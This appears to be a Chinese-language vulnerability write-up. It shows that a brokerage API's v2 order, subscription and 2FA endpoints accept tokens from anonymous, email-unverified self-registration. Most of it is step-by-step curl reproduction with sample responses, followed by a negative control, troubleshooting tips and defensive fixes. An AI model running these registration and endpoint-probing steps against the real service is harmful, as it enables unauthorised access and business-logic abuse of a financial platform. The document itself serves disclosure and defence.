# IOL gateway-api /v2 业务面接受匿名未验证注册令牌

## 结论
`gateway-api` 的 **v2 命名空间**只校验 Bearer 的签名与签发者，
**不校验账户是否通过邮箱验证、是否已开户**（`tiene_cuenta=False`、`tiene_producto_bursatil=False`）。

用一枚**完全匿名、无需邮箱验证**自助注册签发的令牌（RS256，`iss=IOLOauthServer`，`sub` 为递增数字），
以下写/算端点都真实到达业务层：

| 端点 | 观察到的行为 |
|---|---|
| `POST /v2/orders/taxes` | 按输入实时计算 amount / commission / ivaCommission / saleMarketFee，不同标的数值不同 |
| `POST /v2/orders/validate` | 进入真实订单引擎，返回启用状态/最后成交价/余额判定业务码 |
| `POST /v2/orders` | 同上，返回业务拒单码（未生成订单） |
| `POST /v2/Suscripcion/Taxes` | 完成 symbol → 内部 AssetId 解析 |
| `GET/PATCH /v2/Customer/me/two-factor` | 可读写本人 2FA 状态 |
| `GET /v2/portfolio/ARG` | 200，返回真实汇率 |

同一请求去掉 `Authorization` 一律 401，证明是令牌在生效，而非接口匿名开放。

> 影响边界（如实）：订单被业务规则拒绝，事后 `/v2/activities/operations` 返回 `[]`，
> 未生成订单、未取得跨客户数据或写入副作用。风险是**未验证/未开户身份可触达交易与 2FA 业务面**，
> 为后续业务逻辑滥用、批量耗尽计算资源、2FA 状态玩弄提供入口。

## 前置条件
- 能访问网关；无需任何真实凭据。
- 一枚匿名注册签发的令牌：`POST /business-account/register?api-version=1`
  `{"email":"<一次性邮箱>","password":"<自设强口令>","origen":1,"version":1}` → 200 返回 `access_token`
  （注册不校验邮箱归属/无人机校验，详见 kb `iol-gateway-business-account-register-unauth-oauth2-token-is`）。
- 本机代理/fake-ip 必须 `--noproxy '*'`；限速 ≥3s；只做额度内的计算/校验探测。

## 复现

### 1) 令牌被 v2 读面接受
```bash
TOK=<access_token>
curl -sk --noproxy '*' -H "Authorization: Bearer $TOK" \
  'https://<GW>/v2/portfolio/ARG?api-version=1'
```
```json
{"country":"ARG","currency":"ARS","exchangeRate":1579.16,"positions":[],"valuation":0.0}
```

### 2) 税费/佣金计算引擎（门一：数值随输入变化）
```bash
curl -sk --noproxy '*' -X POST 'https://<GW>/v2/orders/taxes?api-version=1' \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '{"type":"limit","asset":"GGAL","settlementTerm":"T0","side":"buy","quantity":1,"market":"BCBA","limitPrice":4950}'
```
```json
{"amount":{"currency":"ARS","value":4950},"commission":{"currency":"ARS","value":24.75},
 "ivaCommission":{"currency":"ARS","value":5.20},"saleMarketFee":{"currency":"ARS","value":2.99}}
```
换标的与数量：
```bash
-d '{"type":"limit","asset":"AL30","settlementTerm":"T0","side":"buy","quantity":10,"market":"BCBA","limitPrice":81390}'
```
```json
{"amount":8139,"commission":40.70,"ivaCommission":0.00,"saleMarketFee":0.81}
```
两组数值不同 → 真实计算引擎，非固定模板。

### 3) 订单引擎真实判定
```bash
curl -sk --noproxy '*' -X POST 'https://<GW>/v2/orders/validate?api-version=1' \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '{"type":"limit","asset":"GGAL","settlementTerm":"T0","side":"buy","quantity":1,"market":"BCBA","limitPrice":100}'
```
判据：`202` + 业务码数组，例如
`MS-ORD-0011`、`MS-ORD-0048`、`MS-ORD-0080`、`MS-ORD-0013`（价格远低于最后成交价）、
`MS-ORD-0009`（余额不足）→ 请求确实进入订单引擎。

### 4) 阴性对照（必须）
```bash
curl -sk --noproxy '*' -X POST 'https://<GW>/v2/orders/taxes?api-version=1' \
  -H 'Content-Type: application/json' -d '<同上 body>'
```
```http
HTTP/1.1 401
{"type":"https://httpstatuses.io/401","title":"Unauthorized","status":401}
```

### 5) 确认无写入副作用
```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TOK" \
  'https://<GW>/v2/activities/operations?api-version=1&country=ARG&currency=ARS'
```
→ `200 []`（未产生订单）

## 判据小结
成立需同时满足：
1. 匿名注册即可拿到被网关接受的 Bearer；
2. 该令牌在 `/v2/orders/taxes` 返回**随输入变化**的真实业务数值；
3. `/v2/orders/validate` 返回订单引擎业务码；
4. 去掉 Authorization 同请求 401；
5. 事后 operations 为空（证明未产生写入）。

## 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| 401 | 令牌缺失/被中间代理剥头/已过期（exp=iat+900s）；重新注册取新 token |
| 404 / 400 | 缺 `api-version=1`，或字段名/枚举值（type/side/settlementTerm/market）不对 |
| 200 但数值恒定 | 命中了 Mock/演示环境；换标的确认 |
| 202 空数组 | 该环境未启用该业务端点 |
| 假 200/假 401 | 本机代理/fake-ip，`--noproxy '*'` 复核 |

## 影响与防守
- 未验证/未开户身份可消耗交易计算与订单校验资源、读写本人 2FA 状态，为业务逻辑滥用提供入口。
- 防守：注册后未验证邮箱/未开户的令牌应只具备 onboarding scope，禁止访问 `/v2/orders/*`、
  `/v2/Suscripcion/*`、`/v2/Customer/*` 等业务面；对计算类端点加配额与来源校验。